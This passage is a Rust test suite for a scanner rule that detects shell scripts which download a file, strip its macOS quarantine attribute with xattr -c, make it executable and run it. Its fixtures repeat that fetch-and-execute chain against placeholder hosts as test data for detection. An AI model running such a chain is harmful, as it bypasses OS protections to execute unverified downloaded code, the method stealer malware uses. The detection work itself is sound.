        let mut body = vec![0xcf, 0xfa, 0xed, 0xfe, 0, 0, 0, 0];
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        let ctx = ScanContext::from_embedded_bytes("x.bin", body, false);
        let (hits, _) = scan_hits(&ctx).expect("scanned");
        assert!(hits.strip.off);
        assert!(hits.strip.state.downloads.is_empty());
        assert_eq!(hits.strip.weight, 0);
        let text = format!("#!/bin/sh\n{CHAIN}/tmp/x\n").into_bytes();
        let ctx = ScanContext::from_embedded_bytes("x.sh", text, false);
        let (hits, _) = scan_hits(&ctx).expect("scanned");
        assert_eq!(hits.strip.weight, 15);
    }

    /// Filler a window carries between steps: no `curl`, `xattr` or `=`.
    fn filler() -> String {
        "echo padding line\n".repeat(200)
    }

    /// Feeds `windows` to [`scan`] in order, with partial lines at inner edges.
    fn stream(windows: &[String]) -> StripHits {
        let mut hits = StripHits::default();
        for (i, w) in windows.iter().enumerate() {
            let (first, last) = (i == 0, i + 1 == windows.len());
            // Real windows are cut mid-line at a non-real edge.
            let cut = format!(
                "{}{w}{}",
                if first { "" } else { "cut-start\n" },
                if last { "" } else { "\ncut-end" }
            );
            scan(cut.as_bytes(), first, last, &mut hits);
        }
        hits
    }

    /// Download, strip, chmod and run in four windows still make the chain.
    #[test]
    fn windows_chain() {
        let hits = stream(&[
            "curl -o /tmp/x https://example.invalid/x\n".into(),
            filler(),
            "xattr -c /tmp/x\n".into(),
            filler(),
            "chmod +x /tmp/x\n".into(),
            filler(),
            "/tmp/x\n".into(),
        ]);
        assert_eq!(hits.weight, 15);
        assert_eq!(hits.target, "/tmp/x");
        // A step missing from every window is no chain.
        let hits = stream(&[
            "curl -o /tmp/x https://example.invalid/x\n".into(),
            filler(),
            "chmod +x /tmp/x\n/tmp/x\n".into(),
        ]);
        assert_eq!(hits.weight, 0);
        assert!(!hits.lost());
    }

    /// Assignments and a `cd` made in earlier windows still apply.
    #[test]
    fn windows_state() {
        let hits = stream(&[
            "STAGE=/tmp/helper\ncd /var/tmp\n".into(),
            filler(),
            "curl -o $STAGE https://example.invalid/h\ncurl -O https://example.invalid/y\n".into(),
            filler(),
            "xattr -c $STAGE\nchmod +x $STAGE\n$STAGE --go\n".into(),
        ]);
        assert_eq!(hits.weight, 10);
        assert_eq!(hits.target, "/tmp/helper");
        let hits = stream(&[
            "cd /tmp\n".into(),
            filler(),
            "curl -o y https://example.invalid/y\nxattr -c y\n".into(),
            filler(),
            "chmod +x y\n./y\n".into(),
        ]);
        assert_eq!(hits.weight, 15);
    }

    /// Window order does not matter: chmod and run may precede the download,
    /// and an assignment behind `&&` still applies later.
    #[test]
    fn windows_any_order() {
        let hits = stream(&[
            "chmod +x /tmp/x\n/tmp/x\n".into(),
            filler(),
            "curl -o /tmp/x https://example.invalid/x\nxattr -c /tmp/x\n".into(),
        ]);
        assert_eq!(hits.weight, 15);
        let hits = stream(&[
            "true && STAGE=/tmp/h\n(cd /tmp; true)\n".into(),
            filler(),
            "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE\n".into(),
        ]);
        assert_eq!(hits.weight, 15);
    }

    /// A dropped step could have made a stronger chain, so a weaker match
    /// found after a drop is marked incomplete; a full-strength one is not.
    #[test]
    fn cap_weaker_match() {
        let junk: String = (0..MAX_TRACKED + 1)
            .map(|i| format!("curl -o /tmp/j{i} U\n"))
            .collect();
        let chain =
            |p: &str, run: &str| format!("curl -o {p} U\nxattr -c {p}\nchmod +x {p}\n{run}\n");
        let weaker = format!(
            "{}{junk}{}",
            chain("/tmp/a", "/tmp/a"),
            chain("/tmp/b", "/tmp/b --go")
        );
        let ctx = ScanContext::from_embedded_bytes("a.sh", weaker.into_bytes(), false);
        let sig = QuarantineStripRule.evaluate(&ctx).expect("applicable");
        assert_eq!(sig.expect("fires").weight, 10);
        assert!(ctx.marked_incomplete("quarantine-strip-exec"));
        let full = format!("{junk}{}", chain("/tmp/b", "/tmp/b"));
        let ctx = ScanContext::from_embedded_bytes("b.sh", full.into_bytes(), false);
        assert_eq!(
            QuarantineStripRule.evaluate(&ctx).unwrap().unwrap().weight,
            15
        );
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// A line cut at a window edge is skipped, so a run with arguments split
    /// after its path is not read as one with none.
    #[test]
    fn windows_edge_lines() {
        let head = "curl -o /tmp/x U\nxattr -c /tmp/x\nchmod +x /tmp/x\n";
        let mut hits = StripHits::default();
        scan(format!("{head}/tmp/x ").as_bytes(), true, false, &mut hits);
        assert_eq!(hits.weight, 0);
        assert!(hits.state.runs.is_empty());
        // The overlap replays the line whole at the start of the next window.
        scan(b"cut\n/tmp/x --go\n", false, true, &mut hits);
        assert_eq!(hits.weight, 10);
        // A non-first window starts after its first newline.
        let mut hits = StripHits::default();
        scan(b"/tmp/hel\nxattr -c /tmp/x\n", false, true, &mut hits);
        assert_eq!(hits.state.strips, vec!["/tmp/x".to_string()]);
        assert_eq!(whole_lines(b"abc", false, true), b"abc");
        assert_eq!(whole_lines(b"abc", true, false), b"abc");
        assert_eq!(whole_lines(b"a\nb\nc", false, false), b"b\n");
    }

    /// A line longer than the overlap is never seen whole, so its edge
    /// segments are kept: a chain on one such line still matches.
    #[test]
    fn windows_long_line() {
        let long = "true; ".repeat(STREAM_OVERLAP / 6 + 10);
        let w1 = format!("echo a\ncurl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; {long}");
        let w2 = format!("{long}/tmp/x\n");
        let mut hits = StripHits::default();
        scan(w1.as_bytes(), true, false, &mut hits);
        scan(w2.as_bytes(), false, true, &mut hits);
        assert_eq!(hits.weight, 15);
        assert_eq!(whole_lines(long.as_bytes(), false, false), long.as_bytes());
    }

    /// Unrelated absolute commands do not crowd the lists or mark the scan
    /// incomplete; ones that could pair are kept.
    #[test]
    fn runs_filtered() {
        let flood: String = (0..300)
            .map(|i| {
                format!(
                    "/usr/local/bin/foo-{i}\nchmod +x /usr/local/bin/foo-{i}\nxattr -c /opt/f{i}\n"
                )
            })
            .collect();
        let body = format!("curl -o /tmp/dl U\n{flood}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        assert!(QuarantineStripRule.evaluate(&ctx).unwrap().is_none());
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
        let mut chain = Chain::default();
        run_text("/tmp/a\n./b\n$C/d\n/opt/e\n", 0, &mut chain);
        let runs: Vec<&str> = chain.runs.iter().map(|(r, _)| r.as_str()).collect();
        assert_eq!(runs, ["/tmp/a", "b", "$C/d"]);
    }

    /// Variable names dropped for `MAX_VARS` make the scan incomplete, never
    /// clean; a chain through a tracked name still matches.
    #[test]
    fn vars_overflow() {
        let junk: String = (0..MAX_VARS).map(|i| format!("J{i}=/opt/j{i}\n")).collect();
        let tail = "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE\n";
        let body = format!("{junk}STAGE=/tmp/h\n{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        let fired = matches!(QuarantineStripRule.evaluate(&ctx), Ok(Some(_)));
        assert!(fired || ctx.marked_incomplete("quarantine-strip-exec"));
        let ok = format!("STAGE=/tmp/h\n{junk}{tail}");
        assert!(eval("b.sh", ok.as_bytes()).is_some());
    }

    /// A script with ~100 variable names, as real stealers have, still reads
    /// complete when its chain runs with arguments (macsync-mb-06).
    #[test]
    fn many_vars_complete() {
        let junk: String = (0..100).map(|i| format!("J{i}=/opt/j{i}\n")).collect();
        let tail = "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE --go\n";
        let body = format!("{junk}STAGE=/tmp/h\n{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        assert!(matches!(QuarantineStripRule.evaluate(&ctx), Ok(Some(_))));
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// The overlap replays steps; they are not tracked twice.
    #[test]
    fn windows_overlap() {
        let w = format!("{CHAIN}/tmp/x\n");
        let hits = stream(&[w.clone(), w.clone(), w]);
        assert_eq!(hits.state.downloads.len(), 1);
        assert_eq!(hits.state.runs.len(), 1);
        assert_eq!(hits.weight, 15);
    }

    /// Past `MAX_TRACKED` the oldest entry goes, and that is reported as lost.
    #[test]
    fn state_cap() {
        let junk = |from: usize, n: usize| -> String {
            (from..from + n)
                .map(|i| format!("curl -o /tmp/j{i} https://example.invalid/j\n"))
                .collect()
        };
        let hits = stream(&[junk(0, MAX_TRACKED), junk(MAX_TRACKED, 10)]);
        assert_eq!(hits.state.downloads.len(), MAX_TRACKED);
        assert_eq!(hits.state.downloads[0], "/tmp/j10");
        assert!(hits.lost());
        // Many distinct relative strips before any download are not lost steps.
        let strips: String = (0..MAX_TRACKED + 5)
            .map(|i| format!("xattr -c s{i}\n"))
            .collect();
        let hits = stream(&[strips]);
        assert_eq!(hits.state.strips.len(), MAX_TRACKED);
        assert!(!hits.lost());
        // A path past `MAX_ENTRY` is not stored.
        let long = format!("curl -o /tmp/{} U\n", "a".repeat(MAX_ENTRY));
        let hits = stream(&[long]);
        assert!(hits.state.downloads.is_empty());
        assert!(hits.lost());
    }

    /// Carried state never exceeds its bound, however much a script feeds it.
    #[test]
    fn state_bound() {
        let mut hits = StripHits::default();
        for round in 0..20 {
            let w: String = (0..MAX_TRACKED)
                .map(|i| {
                    let p = format!("/tmp/{round}-{i}-{}", "p".repeat(900));
                    format!("curl -o {p} U\nxattr -c {p}\nchmod +x {p}\n{p}\n")
                })
                .collect();
            scan(w.as_bytes(), false, false, &mut hits);
        }
        let s = &hits.state;
        for n in [
            s.downloads.len(),
            s.strips.len(),
            s.chmods.len(),
            s.runs.len(),
        ] {
            assert!(n <= MAX_TRACKED);
        }
        let bytes: usize = s
            .downloads
            .iter()
            .chain(&s.strips)
            .chain(&s.chmods)
            .map(String::len)
            .sum::<usize>()
            + s.runs.iter().map(|(r, _)| r.len()).sum::<usize>();
        assert!(bytes <= 4 * MAX_TRACKED * MAX_ENTRY);
        assert!(hits.lost());
    }

    /// A chain whose download was dropped for a cap is "could not check",
    /// not "clean"; one that survives still fires.
    #[test]
    fn cap_not_clean() {
        let junk: String = (0..MAX_TRACKED + 1)
            .map(|i| format!("curl -o /tmp/j{i} U\n"))
            .collect();
        let tail = "xattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x\n";
        let first = format!("curl -o /tmp/x U\n{junk}{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", first.into_bytes(), false);
        assert!(matches!(
            QuarantineStripRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
        let last = format!("{junk}curl -o /tmp/x U\n{tail}");
        assert!(eval("b.sh", last.as_bytes()).is_some());
    }

    fn eval(name: &str, body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes(name, body.to_vec(), false);
        QuarantineStripRule.evaluate(&ctx).expect("applicable")
    }

    /// The rule reports the tier and the target.
    #[test]
    fn rule_signal() {
        let body = format!("#!/bin/sh\n{CHAIN}/tmp/x\n");
        let sig = eval("x.sh", body.as_bytes()).expect("fires");
        assert_eq!(sig.id, "quarantine-strip-exec");
        assert_eq!(sig.weight, 15);
        assert!(sig.description.contains("/tmp/x"));
        assert!(sig.description.contains("no arguments"));
    }

    /// Strings scattered in a binary are not a script.
    #[test]
    fn binary_ignored() {
        let mut body = vec![0u8; 600];
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("x.bin", &body).is_none());
    }

    /// A non-ASCII header comment, even one cut mid-character at the
    /// prefix end, is still script text (#508).
    #[test]
    fn non_ascii_header() {
        let body = format!(
            "#!/bin/sh\n# {}\n{CHAIN}/tmp/x\n",
            "日本語のコメント".repeat(20)
        );
        assert!(eval("x.sh", body.as_bytes()).is_some());
        let mut cut = b"#!/bin/sh\n# a".to_vec();
        while cut.len() < 511 {
            cut.extend_from_slice("é".as_bytes());
        }
        assert_eq!(cut.len(), 511);
        cut.extend_from_slice("é\n".as_bytes());
        cut.extend_from_slice(format!("{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("y.sh", &cut).is_some());
        let mut stray = format!("#!/bin/sh\n# {}", "日本語".repeat(40)).into_bytes();
        stray.push(0xE9);
        stray.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("z.sh", &stray).is_some());
    }

    /// Valid UTF-8 that is mostly control characters is still not text.
    #[test]
    fn control_prefix_ignored() {
        let mut body = "\u{1}\u{85}".repeat(150).into_bytes();
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("x.bin", &body).is_none());
    }

    /// A match in documentation is not run by anything.
    #[test]
    fn docs_ignored() {
        let body = format!("{CHAIN}/tmp/x\n");
        assert!(eval("README.md", body.as_bytes()).is_none());
    }

    /// File-controlled target text is escaped in the description.
    #[test]
    fn target_escaped() {
        let t = "'/tmp/a,b;c'";
        let body = format!("curl -o {t} U && xattr -c {t} && chmod +x {t} && {t}\n");
        let sig = eval("x.sh", body.as_bytes()).expect("fires");
        assert!(sig.description.contains("/tmp/a%2Cb%3Bc"));
    }
}
